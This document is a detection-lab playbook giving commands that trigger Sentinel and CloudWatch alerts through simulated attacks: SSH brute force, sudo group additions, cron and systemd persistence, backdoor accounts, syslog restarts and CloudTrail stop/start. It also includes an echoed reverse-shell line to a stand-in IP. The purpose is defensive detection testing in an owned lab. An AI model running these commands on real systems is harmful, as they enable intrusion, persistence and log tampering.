# Attack Simulation Playbook

This playbook contains the exact commands to trigger each detection deployed in this lab.

- **Azure** (Sentinel rules): run from an SSH session on the workload VM via Azure Bastion, starting at [Before You Start](#before-you-start).
- **AWS** (CloudWatch alarms): run from an SSM session on the EC2 instance. Jump to [AWS Attack Simulation](#aws-attack-simulation).

> **Important:** These are authorized simulations on a lab environment you own. Never run these commands on systems you don't own or without written authorization.

---

## Before You Start

### Connect to the VM

1. Open the [Azure Portal](https://portal.azure.com)
2. Navigate to your resource group → the Ubuntu VM → **Connect → Bastion**
3. Enter your admin username (default: `azureadmin`) and your SSH private key
4. Click **Connect** — a browser-based terminal opens

Alternatively, use the Azure CLI:

```bash
az network bastion ssh \
  --name <prefix>-bastion \
  --resource-group <prefix>-soc-rg \
  --target-resource-id /subscriptions/<sub-id>/resourceGroups/<prefix>-soc-rg/providers/Microsoft.Compute/virtualMachines/<prefix>-workload-vm \
  --auth-type ssh-key \
  --username azureadmin \
  --ssh-key ~/.ssh/azure_soc_key
```

### Verify logs are flowing first

In Log Analytics → Logs, run this before simulating any attacks:

```kql
Syslog
| where TimeGenerated >= ago(5m)
| summarize count() by Facility
```

If `auth` and `authpriv` are in the results, the pipeline is healthy. If not, see [Troubleshooting](troubleshooting.md).

### Expected timeline

After running a simulation command:
- **1–3 min**: The log event appears in Log Analytics (Syslog table)
- **5–10 min**: Sentinel's scheduled rule fires and creates an alert
- **Up to 10 min**: The alert groups into an incident

---

## Simulation 1 — SSH Brute Force (T1110.001)

**Rule:** SSH Brute Force Detected | Severity: Medium

This simulates a brute force attack from an external IP by generating failed SSH authentication attempts directly on the VM using `ssh` with wrong passwords.

### Run on the VM

```bash
# Generate 6 failed SSH login attempts against localhost
# (-o StrictHostKeyChecking=no to avoid host key prompts)
for i in $(seq 1 6); do
  ssh -o StrictHostKeyChecking=no \
      -o ConnectTimeout=3 \
      -o BatchMode=yes \
      azureadmin@127.0.0.1 \
      "echo test" 2>/dev/null || true
done
echo "Done. Wait 5-10 minutes then check Sentinel."
```

This generates 6 "Failed password" (or "Connection refused") entries in `/var/log/auth.log` which AMA forwards to Log Analytics.

### Verify the log arrived (Log Analytics)

```kql
Syslog
| where Facility in ("auth", "authpriv")
| where SyslogMessage has "Failed password"
| where TimeGenerated >= ago(15m)
| project TimeGenerated, HostIP, SyslogMessage
| order by TimeGenerated desc
```

Expect 6 rows. If you see them, the detection rule will fire within one query cycle (~5 minutes).

### Clean up

No cleanup needed — these are ephemeral log entries.

---

## Simulation 2 — Privilege Escalation: Sudo Group Add (T1548.003)

**Rule:** User Added to Sudo Group | Severity: High

This simulates an attacker adding a newly created account to the sudo group to gain root-level access.

### Run on the VM (requires sudo)

```bash
# Create a test user
sudo useradd -m sim-attacker

# Add them to the sudo group (this is the trigger)
sudo usermod -aG sudo sim-attacker

echo "Done. Check /var/log/auth.log for 'to group sudo' then wait for Sentinel."
```

### Verify the log arrived

```kql
Syslog
| where Facility == "authpriv"
| where SyslogMessage has_any ("to group sudo", "to group wheel", "added to group")
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up (important — remove the test account)

```bash
sudo userdel -r sim-attacker
```

---

## Simulation 3 — Persistence: Cron Job (T1053.003)

**Rule:** Cron Job Created by Non-Root User | Severity: Medium

This simulates an attacker installing a cron job under a non-privileged user to execute a script on a schedule.

### Run on the VM

```bash
# Create a test user to simulate attacker account
sudo useradd -m sim-cronjob

# Switch to the test user and install a cron job
sudo -u sim-cronjob crontab -e
```

When the editor opens, add this line and save (Ctrl+X in nano, `:wq` in vim):

```
* * * * * echo "persistence" >> /tmp/sim-cron.log
```

Alternatively, inject non-interactively:

```bash
sudo -u sim-cronjob bash -c 'echo "* * * * * echo persistence >> /tmp/sim-cron.log" | crontab -'
echo "Cron installed. Check Sentinel in 5-10 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility == "cron"
| where SyslogMessage has_any ("REPLACE", "new job", "BEGIN EDIT")
| where SyslogMessage !has "root"
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up

```bash
sudo -u sim-cronjob crontab -r
sudo userdel -r sim-cronjob
rm -f /tmp/sim-cron.log
```

---

## Simulation 4 — Persistence: New User Account (T1136.001)

**Rule:** New Local User Account Created | Severity: High

This simulates an attacker creating a backdoor account for persistent access.

### Run on the VM

```bash
# Create a suspicious new account
sudo useradd -m -s /bin/bash backdoor-user
echo "User created. Check Sentinel in 5-10 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility in ("auth", "authpriv")
| where SyslogMessage has_any ("new user:", "useradd[")
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up

```bash
sudo userdel -r backdoor-user
```

---

## Simulation 5 — Defense Evasion: Syslog Daemon Restart (T1070.002)

**Rule:** Syslog Daemon Stopped or Restarted | Severity: High

This simulates an attacker restarting syslog to roll log files or cover tracks. Note: restarting (not killing) the daemon will still generate a record that Sentinel can detect.

> **Warning:** There is a brief window (seconds) after `systemctl stop rsyslog` during which logs are NOT forwarded. This is intentional — it demonstrates why this is a high-severity alert.

### Run on the VM

```bash
# Restart rsyslog (generates stop + start events)
sudo systemctl restart rsyslog
echo "rsyslog restarted. The stop event should be in Sentinel in 5-10 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility in ("daemon", "syslog")
| where ProcessName in ("rsyslogd", "systemd")
| where SyslogMessage has_any ("exiting", "stopping", "Stopping rsyslog", "Started rsyslog")
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, ProcessName, SyslogMessage
```

### Clean up

No cleanup needed.

---

## Simulation 6 — Privilege Escalation: Multiple Failed Sudo (T1548.003)

**Rule:** Repeated Failed Sudo Attempts | Severity: Medium

This simulates an attacker trying to escalate privileges via repeated sudo attempts with wrong passwords.

### Run on the VM

```bash
# Generate 4 failed sudo attempts (threshold is 3 in 15 minutes)
for i in $(seq 1 4); do
  echo "wrongpassword" | sudo -S -k ls 2>/dev/null || true
  sleep 2
done
echo "Done. Sentinel should alert within 15 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility == "authpriv"
| where SyslogMessage has "sudo"
| where SyslogMessage has_any ("authentication failure", "incorrect password attempt")
| where TimeGenerated >= ago(20m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up

No cleanup needed.

---

## Simulation 7 — Persistence: Systemd Service (T1543.002)

**Rule:** New Systemd Service Installed | Severity: Medium

This simulates an attacker installing a malicious persistence mechanism as a systemd service.

### Run on the VM

```bash
# Create a fake malicious service file
sudo tee /etc/systemd/system/sim-malware.service > /dev/null <<EOF
[Unit]
Description=Simulation Service

[Service]
ExecStart=/bin/sleep 3600

[Install]
WantedBy=multi-user.target
EOF

# Enable it (this creates the symlink that triggers the rule)
sudo systemctl enable sim-malware.service
echo "Service enabled. Check Sentinel in 5-10 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility == "daemon"
| where ProcessName == "systemd"
| where SyslogMessage has "Created symlink"
| where SyslogMessage has ".service"
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up

```bash
sudo systemctl disable sim-malware.service
sudo rm /etc/systemd/system/sim-malware.service
sudo systemctl daemon-reload
```

---

## Simulation 8 — Defense Evasion / Persistence: Password Change (T1098)

**Rule:** Account Password Changed | Severity: Medium

This simulates an attacker changing an account's password after compromising it, to lock out the legitimate user.

### Run on the VM

```bash
# Create a target account
sudo useradd -m sim-victim

# Change their password (this is the trigger)
# Use any password — the value itself doesn't matter for the detection
echo "sim-victim:<any-password>" | sudo chpasswd
echo "Password changed. Check Sentinel in 5-10 minutes."
```

### Verify the log arrived

```kql
Syslog
| where Facility == "authpriv"
| where SyslogMessage has_any ("password changed for", "chpasswd:")
| where TimeGenerated >= ago(15m)
| project TimeGenerated, Computer, SyslogMessage
```

### Clean up

```bash
sudo userdel -r sim-victim
```

---

## Checking Incidents in Sentinel

After running simulations, check for generated incidents:

1. Open [Microsoft Sentinel](https://portal.azure.com) → your workspace
2. Navigate to **Threat Management → Incidents**
3. Filter by **Severity** (High, Medium) and **Time** (last 24 hours)
4. Click an incident to:
   - See the alert details and raw KQL results
   - Explore entity timelines (click a Host or IP entity)
   - Review the MITRE technique tag
   - Set status to "Closed" after investigation (to keep the queue clean)

### Check all active alerts (even if not grouped into incidents yet)

```kql
SecurityAlert
| where TimeGenerated >= ago(24h)
| project TimeGenerated, AlertName, AlertSeverity, Description
| order by TimeGenerated desc
```

---

## Full Lab Run Checklist

```
[ ] Deploy infrastructure (terraform apply)
[ ] Verify logs are flowing (Syslog query in Log Analytics)
[ ] Connect to VM via Bastion
[ ] Simulation 1: SSH Brute Force      → Rule 1 fires
[ ] Simulation 2: Sudo Group Add       → Rule 2 fires
[ ] Simulation 3: Cron Job             → Rule 3 fires
[ ] Simulation 4: New User Account     → Rule 4 fires
[ ] Simulation 5: Syslog Restart       → Rule 7 fires
[ ] Simulation 6: Failed Sudo          → Rule 6 fires
[ ] Simulation 7: Systemd Service      → Rule 9 fires
[ ] Simulation 8: Password Change      → Rule 8 fires
[ ] Check Sentinel Incidents panel
[ ] Open SOC Detection Dashboard workbook
[ ] Investigate at least one incident end-to-end
[ ] Clean up all test accounts/services
[ ] terraform destroy (to stop billing)
```

---

# AWS Attack Simulation

The same behaviours, triggered on the EC2 instance over SSM Session Manager. Each one fires a CloudWatch alarm, which emails you through SNS. Detection logic is explained in [aws-detection-reference.md](aws-detection-reference.md).

This sequence was run end to end against a live deployment. **11 of 13 detections fired**, plus GuardDuty → EventBridge → email. Root SSH login and console-login-without-MFA can't be triggered safely (the first is blocked by the hardening) and are covered by pattern tests.

## Before You Start (AWS)

1. Set `alert_email` in `environments/aws/terraform.tfvars`, then `make deploy target=aws`.
2. **Confirm the SNS subscription.** AWS emails "AWS Notification - Subscription Confirmation". No alerts are delivered until you click the link.
3. **Wait 5–10 minutes after apply.** cloud-init is still installing the SSM and CloudWatch agents; connecting earlier gives `TargetNotConnected`.
4. Connect:
   ```bash
   cd environments/aws
   terraform output -raw ssm_connect_command   # prints the command; run what it prints
   ```
   SSM starts in `sh` as `ssm-user`. Type `bash` first.

> **Expect two alarms already in ALARM after deploy.** "New local account" and "sudo group add" fire at boot when cloud-init creates the `ubuntu` user (and later `lxd`, `cwagent`, and `ssm-user` on first connect). That's correct behaviour on real logs. Wait ~5–10 minutes for them to reset to OK before running Block C, or they won't email again.

### Expected timeline (AWS)

- **< 1 min**: log line reaches its CloudWatch log group
- **1–3 min**: alarm moves to ALARM (sudo brute force uses a 15-minute window)
- **~1 min after that**: email arrives
- **5–15 min**: CloudTrail events (detections 11–13) reach CloudWatch, because CloudTrail delivery is slower

## Block A — No setup needed

```bash
# SSH brute force (T1110.001): no inbound port is open, so attack localhost from inside
for i in 1 2 3 4 5 6; do ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=3 baduser@localhost true; done

# Cron persistence (T1053.003): ssm-user is non-root
(crontab -l 2>/dev/null; echo "*/30 * * * * /bin/true") | crontab -

# Systemd service (T1543.002)
sudo systemctl enable cron

# Reverse shell indicator (T1059.004): echoed only, never executed; caught in the SSM transcript
echo "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"
```

Alarms: `ssh-brute-force`, `cron-persistence`, `systemd-service-installed`, `reverse-shell`.

## Block B — Health check: is auditd reaching syslog?

```bash
sudo grep -c 'type=SYSCALL' /var/log/syslog
```

Any number above 0 means auditd events are forwarded. If it's **0**, see [auditd events never reach syslog](troubleshooting.md#auditd-events-never-reach-syslog-audit-3x).

## Block C — Attacker account (wait for the boot alarms to reset first)

```bash
sudo useradd -m -s /bin/bash eve                # T1136.001 → new-local-account
echo 'eve:LabOnly2026' | sudo chpasswd          # T1098     → account-password-changed
sudo usermod -aG sudo eve                       # T1548.003 → sudo-group-add
```

Run each line once. Running `useradd` twice fails with "user already exists", which is harmless.

## Block D — Failed sudo as eve

```bash
sudo -iu eve          # become eve, no password needed (ssm-user has sudo)
sudo -k; sudo true    # enter a WRONG password at all 3 prompts
sudo -k; sudo true    # again, 3 more wrong passwords
exit
```

Alarm: `sudo-brute-force` (2 failed commands = 4 log lines ≥ threshold 3).

## Block E — Syslog stopped (run last)

```bash
sudo systemctl restart rsyslog
```

Alarm: `syslog-daemon-stopped`.

## Block F — From your own terminal (not the instance)

```bash
cd environments/aws

# GuardDuty → EventBridge → SNS (requires enable_threat_detection = true)
aws guardduty create-sample-findings \
  --detector-id "$(terraform output -raw guardduty_detector_id)" \
  --finding-types 'Backdoor:EC2/C&CActivity.B!DNS'

# CloudTrail tampering (T1562.008): stop, then immediately restart
aws cloudtrail stop-logging  --name soc-trail
aws cloudtrail start-logging --name soc-trail
aws cloudtrail get-trail-status --name soc-trail --query IsLogging   # must be true
```

The sample finding emails within a minute or two (subject "AWS Notification Message"). The CloudTrail alarm fires on the **StartLogging** event 3–15 minutes later. The stopped trail never delivers its own StopLogging. See [aws-detection-reference.md](aws-detection-reference.md#notes-per-detection).

If you're signed in to the AWS console **as root** during the test, `root-account-usage` fires too. That's a true positive.

## Check Results

```bash
aws cloudwatch describe-alarms --alarm-name-prefix soc-det- \
  --query 'MetricAlarms[].[StateValue,AlarmName]' --output text | sort
```

Or open the dashboard: `terraform output -raw detections_dashboard_url`.

Alarms return to OK one quiet period after the activity stops, so check soon after the simulations, or use **CloudWatch → Alarms → (alarm) → History**.

## Clean Up (AWS)

```bash
make destroy target=aws
```

This removes everything, including eve, the cron job, and the instance. The KMS key enters a 7-day pending-deletion window (no charge).

## Full Lab Run Checklist (AWS)

```
[ ] Set alert_email, deploy (make deploy target=aws)
[ ] Confirm the SNS subscription email
[ ] Wait 5–10 min, connect via SSM, run `bash`
[ ] Block A: SSH brute force, cron, systemd, reverse shell  → 4 alarms
[ ] Block B: auditd health check returns > 0
[ ] Block C: eve + password + sudo group (after boot alarms reset) → 3 alarms
[ ] Block D: 2 failed sudo commands as eve                 → sudo-brute-force
[ ] Block E: restart rsyslog                               → syslog-daemon-stopped
[ ] Block F: GuardDuty sample + CloudTrail stop/start      → email + cloudtrail-tampering
[ ] Check alarms / detections dashboard, take screenshots
[ ] make destroy target=aws, confirm nothing remains
```
